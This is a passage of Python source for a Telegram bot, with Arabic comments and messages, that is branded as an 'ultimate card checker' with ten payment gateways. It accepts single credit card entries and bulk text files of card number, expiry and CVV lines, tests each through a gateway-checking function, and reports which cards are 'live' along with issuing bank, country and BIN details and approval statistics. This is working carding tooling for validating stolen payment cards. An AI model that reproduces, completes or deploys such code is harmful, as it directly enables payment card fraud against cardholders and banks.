        msg = bot.reply_to(message, "🔄 جاري فحص البطاقة...")
        
        result = process_card(card)
        
        if result:
            # تنسيق النتيجة
            card_display = card
            status = result['status']
            message_text = result['message']
            gateway = result.get('gateway', 'N/A')
            bin_info = result['bin_info']
            
            bank = bin_info.get('bank', 'UNKNOWN')
            country = bin_info.get('country', 'UNKNOWN')
            emoji = bin_info.get('emoji', '🏳️')
            scheme = bin_info.get('scheme', 'UNKNOWN')
            card_type = bin_info.get('type', 'UNKNOWN')
            
            if status == 'live':
                status_icon = '✅'
                status_color = 'GREEN'
            else:
                status_icon = '❌'
                status_color = 'RED'
            
            output = f"""
✘ 𝗖𝗮𝗿𝗱  ➜ <code>{card_display}</code>
✘ 𝐬𝐭𝐚𝐭𝐮𝐬 ➤ <b>{status_icon} {message_text}</b>
✘ 𝐆𝐚𝐭𝐞𝐰𝐚𝐲 ➤ {gateway}
━━━━━━━━━━━━━━━━━
✘ 𝗕𝗜𝗡 ➤ {card[:6]} - {scheme} - {card_type}
✘ 𝐂𝐨𝐮𝐧𝐭𝐫𝐲 ➤ {country} {emoji}
✘ 𝐈𝐬𝐬𝐮𝐞𝐫 ➤ {bank}
━━━━━━━━━━━━━━━━━
✘ 𝒅𝒆𝒗 ➤ @SY_AE | @SY_Z4
"""
            
            # تحديث الإحصائيات
            with stats_lock:
                stats['total'] += 1
                if status == 'live':
                    stats['approved'] += 1
                else:
                    stats['declined'] += 1
            
            bot.edit_message_text(output, msg.chat.id, msg.message_id)
        else:
            bot.edit_message_text("❌ فشل تحليل البطاقة", msg.chat.id, msg.message_id)
            
    except Exception as e:
        bot.reply_to(message, f"❌ خطأ: {str(e)[:50]}")

@bot.message_handler(content_types=['document'])
def file_check(message):
    """فحص ملف بطاقات"""
    user_id = message.from_user.id
    
    # التحقق من القنوات الإجبارية (إذا وجدت)
    passed, not_joined = check_forced_channels(user_id)
    if not passed:
        markup = types.InlineKeyboardMarkup()
        for username, link in not_joined:
            markup.add(types.InlineKeyboardButton(f"📢 انضم إلى {username}", url=link))
        markup.add(types.InlineKeyboardButton("✅ تحققت من الاشتراك", callback_data="check_channels"))
        bot.reply_to(message, "🔒 يرجى الاشتراك في القنوات التالية أولاً:", reply_markup=markup)
        return
    
    try:
        # تحميل الملف
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        # حفظ الملف مؤقتاً
        filename = f"cards_{int(time.time())}.txt"
        with open(filename, 'wb') as f:
            f.write(downloaded_file)
        
        # قراءة البطاقات
        with open(filename, 'r', encoding='utf-8', errors='ignore') as f:
            cards = [line.strip() for line in f if line.strip()]
        
        if not cards:
            bot.reply_to(message, "❌ الملف فارغ")
            os.remove(filename)
            return
        
        total = len(cards)
        approved = 0
        declined = 0
        errors = 0
        
        # رسالة البداية
        status_msg = bot.reply_to(message, f"🔄 بدء فحص {total} بطاقة...")
        
        # إنشاء كيبورد التحكم
        markup = types.InlineKeyboardMarkup(row_width=1)
        markup.add(types.InlineKeyboardButton("🛑 إيقاف الفحص", callback_data="stop_scan"))
        bot.edit_message_text(f"🔄 جاري الفحص... 0/{total}", message.chat.id, status_msg.message_id, reply_markup=markup)
        
        # فحص البطاقات
        for i, card in enumerate(cards, 1):
            # التحقق من الإيقاف
            if os.path.exists('stop.stop'):
                bot.edit_message_text(f"⏹️ تم إيقاف الفحص بعد {i-1} بطاقة", 
                                     message.chat.id, status_msg.message_id)
                os.remove('stop.stop')
                break
            
            # فحص البطاقة
            result = process_card(card)
            
            if result:
                if result['status'] == 'live':
                    approved += 1
                    # إرسال النتيجة فوراً
                    card_display = card
                    bin_info = result['bin_info']
                    
                    output = f"""
✅ <b>بطاقة صالحة</b> [{i}/{total}]
━━━━━━━━━━━━━━━━━━━━━
💳 <b>الرقم:</b> <code>{card_display}</code>
📊 <b>الحالة:</b> ✅ {result['message']}
🔰 <b>البوابة:</b> {result.get('gateway', 'N/A')}

🏦 <b>معلومات BIN:</b>
🔢 <b>النوع:</b> {bin_info.get('scheme', 'UNKNOWN')} - {bin_info.get('type', 'UNKNOWN')}
🏛 <b>البنك:</b> {bin_info.get('bank', 'UNKNOWN')}
🌍 <b>الدولة:</b> {bin_info.get('country', 'UNKNOWN')} {bin_info.get('emoji', '')}
━━━━━━━━━━━━━━━━━━━━━
👑 @SY_AE | @SY_Z4
"""
                    bot.send_message(message.chat.id, output)
                else:
                    declined += 1
            else:
                errors += 1
            
            # تحديث رسالة التقدم كل 5 بطاقات
            if i % 5 == 0:
                progress = f"🔄 التقدم: {i}/{total} | ✅ {approved} | ❌ {declined} | ⚠️ {errors}"
                bot.edit_message_text(progress, message.chat.id, status_msg.message_id, reply_markup=markup)
        
        # تحديث الإحصائيات
        with stats_lock:
            stats['total'] += approved + declined
            stats['approved'] += approved
            stats['declined'] += declined
            stats['error'] += errors
        
        # رسالة النهاية
        final = f"""✅ <b>اكتمل الفحص!</b>
━━━━━━━━━━━━━━━━━━━━━
📊 الإجمالي: {total}
✅ موافقة: {approved}
❌ مرفوضة: {declined}
⚠️ أخطاء: {errors}
━━━━━━━━━━━━━━━━━━━━━
👑 @SY_AE | @SY_Z4"""
        
        bot.edit_message_text(final, message.chat.id, status_msg.message_id)
        
        # حذف الملف المؤقت
        os.remove(filename)
        
    except Exception as e:
        bot.reply_to(message, f"❌ خطأ: {str(e)[:100]}")

@bot.message_handler(commands=['stats'])
def stats_command(message):
    """عرض الإحصائيات - متاح للجميع"""
    with stats_lock:
        total = stats['total']
        approved = stats['approved']
        declined = stats['declined']
        errors = stats['error']
        
        success_rate = (approved / total * 100) if total > 0 else 0
        
        output = f"""
📊 <b>إحصائيات البوت</b>
━━━━━━━━━━━━━━━━━━━━━
✅ الموافقات: {approved}
❌ المرفوضات: {declined}
⚠️ الأخطاء: {errors}
📈 الإجمالي: {total}
🎯 نسبة النجاح: {success_rate:.1f}%
━━━━━━━━━━━━━━━━━━━━━
👑 @SY_AE | @SY_Z4
"""
    
    bot.reply_to(message, output)

# ==================== أوامر الادمن (لإدارة القنوات الإجبارية) ====================

@bot.message_handler(commands=['admin'])
def admin_panel(message):
    """لوحة تحكم الادمن"""
    if message.from_user.id not in ADMIN_IDS:
        bot.reply_to(message, "❌ هذا الأمر للمشرفين فقط")
        return
    
    text = """
👑 <b>لوحة تحكم الادمن</b>
━━━━━━━━━━━━━━━━━━━━━

📢 <b>إدارة القنوات الإجبارية:</b>
/addchannel @username link - إضافة قناة
/removechannel @username - حذف قناة
/channels - عرض القنوات

📊 <b>الإحصائيات:</b>
/stats - إحصائيات البوت
"""
    
    bot.reply_to(message, text)

@bot.message_handler(commands=['addchannel'])
def add_channel(message):
    """إضافة قناة إجبارية"""
    if message.from_user.id not in ADMIN_IDS:
        return
    
    try:
        parts = message.text.split()
        if len(parts) < 3:
            bot.reply_to(message, "❌ الصيغة: /addchannel @username https://t.me/link")
            return
        
        username = parts[1]
        link = parts[2]
        
        add_channel_db(username, link, message.from_user.id)
        bot.reply_to(message, f"✅ تم إضافة القناة {username}")
        
    except Exception as e:
        bot.reply_to(message, f"❌ خطأ: {str(e)[:50]}")

@bot.message_handler(commands=['removechannel'])
def remove_channel(message):
    """حذف قناة إجبارية"""
    if message.from_user.id not in ADMIN_IDS:
        return
    
    try:
        username = message.text.replace('/removechannel', '').strip()
        if not username:
            bot.reply_to(message, "❌ الصيغة: /removechannel @username")
            return
        
        remove_channel_db(username)
        bot.reply_to(message, f"✅ تم حذف القناة {username}")
        
    except Exception as e:
        bot.reply_to(message, f"❌ خطأ: {str(e)[:50]}")

@bot.message_handler(commands=['channels'])
def show_channels(message):
    """عرض القنوات الإجبارية"""
    if message.from_user.id not in ADMIN_IDS:
        return
    
    channels = get_forced_channels()
    
    if not channels:
        bot.reply_to(message, "📢 لا توجد قنوات إجبارية")
        return
    
    text = "📢 <b>القنوات الإجبارية</b>\n━━━━━━━━━━━━━━━━━━━━━\n\n"
    for i, (username, link) in enumerate(channels, 1):
        text += f"{i}. {username}\n🔗 {link}\n\n"
    
    bot.reply_to(message, text)

# ==================== معالج الأزرار ====================

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    """معالج الأزرار"""
    if call.data == "stop_scan":
        with open("stop.stop", "w") as f:
            f.write("stop")
        bot.answer_callback_query(call.id, "⏹️ سيتم إيقاف الفحص")
    
    elif call.data == "check_channels":
        user_id = call.from_user.id
        passed, not_joined = check_forced_channels(user_id)
        
        if passed:
            bot.answer_callback_query(call.id, "✅ تم التحقق بنجاح!")
            bot.delete_message(call.message.chat.id, call.message.message_id)
            start_command(call.message)
        else:
            bot.answer_callback_query(call.id, "❌ لم تشترك في جميع القنوات بعد!", show_alert=True)
    
    elif call.data == "file":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id, "📁 أرسل ملف txt يحتوي على البطاقات")
    
    elif call.data == "single":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id, "💳 أرسل /chk متبوعاً بالبطاقة\nمثال: /chk 4111111111111111|12|2025|123")
    
    elif call.data == "stats":
        bot.answer_callback_query(call.id)
        # عرض الإحصائيات
        with stats_lock:
            total = stats['total']
            approved = stats['approved']
            declined = stats['declined']
            errors = stats['error']
            success_rate = (approved / total * 100) if total > 0 else 0
        
        output = f"""
📊 <b>إحصائيات البوت</b>
━━━━━━━━━━━━━━━━━━━━━
✅ الموافقات: {approved}
❌ المرفوضات: {declined}
⚠️ الأخطاء: {errors}
📈 الإجمالي: {total}
🎯 نسبة النجاح: {success_rate:.1f}%
━━━━━━━━━━━━━━━━━━━━━
👑 @SY_AE | @SY_Z4
"""
        bot.send_message(call.message.chat.id, output)
    
    elif call.data == "stop":
        bot.answer_callback_query(call.id)

# ==================== تشغيل البوت ====================
if __name__ == "__main__":
    print(f"""
╔══════════════════════════════════════════════════════════════╗
║   🤖 ULTIMATE CARD CHECKER - ADMIN CONTROLLED CHANNELS 🤖   ║
║   🔥 10 بوابات حقيقية | بدون اشتراك إجباري                  ║
║   👑 @SY_AE | @SY_Z4                                         ║
╚══════════════════════════════════════════════════════════════╝
    """)
    print("✅ البوت يعمل...")
    print("⚠️ اضغط Ctrl+C للإيقاف")
    
    try:
        bot.infinity_polling()
    except KeyboardInterrupt:
        print("\n⚠️ تم إيقاف البوت")